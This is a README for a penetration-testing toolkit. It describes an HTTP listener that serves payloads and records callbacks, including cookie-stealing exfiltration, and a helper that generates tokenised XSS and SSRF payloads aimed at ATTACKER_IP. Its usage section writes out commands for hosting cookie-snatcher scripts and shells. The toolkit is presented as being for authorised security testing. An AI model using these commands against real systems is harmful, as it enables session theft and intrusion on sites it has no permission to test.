# oob-toolkit

Two thin, **stdlib-only** Python 3 helpers for authorised security testing
(CTF, labs, and engagements you have scope for). No third-party dependencies —
clone or `curl` the files straight onto your testing box and run.

| file | job |
|------|-----|
| `oob.py` | catch-all HTTP listener: serves payload files **and** logs every request (path, query, headers, and POST body) to the console + `oob.log`. Unlike `python3 -m http.server`, it records POST bodies — so cookie/keylogger exfil is captured. |
| `plm.py` | stamps each payload with a unique token, records `token → payload → target` in `payloads.jsonl`, and later tells you which tokens fired by scanning an OOB log. |

These do the **receiving and bookkeeping**, not payload discovery. Use a real
engine for that — `dalfox` (XSS), `sqlmap` (SQLi), `Gopherus` / `SSRFmap`
(SSRF/FastCGI). When the target can't reach you directly (egress-filtered or
DNS-only exfil), point `plm find` at an [interactsh](https://github.com/projectdiscovery/interactsh)
log instead of `oob.log`.

## Install

```bash
git clone https://github.com/Qisuk/oob-toolkit.git
# or just grab one file:
curl -O https://raw.githubusercontent.com/Qisuk/oob-toolkit/main/oob.py
```

## Typical loop

```bash
# 1. host payloads + listen (run from a dir holding xss.js, cookie_snatcher.js, shells)
python3 oob.py -p 8000 -d ./www

# 2. mint tokenised payloads (new terminal); paste the output into the target
python3 plm.py generate -t xss  --host ATTACKER_IP:8000 --target 'http://app/login (username)'
python3 plm.py generate -t ssrf --host ATTACKER_IP:8000 --target 'http://app:9000/api/admin/healthcheck'

# 3. after testing, see which ones called back
python3 plm.py find --log oob.log
python3 plm.py find --uid 9f3a1c2b7e44     # check a single token
```

`generate` types: `xss`, `ssrf`, `blind` (generic callback to embed by hand).
Edit the `TEMPLATES` dict in `plm.py` to add your own.

## Scope / legal

For use only against systems you are explicitly authorised to test. You are
responsible for staying within scope. See `LICENSE`.
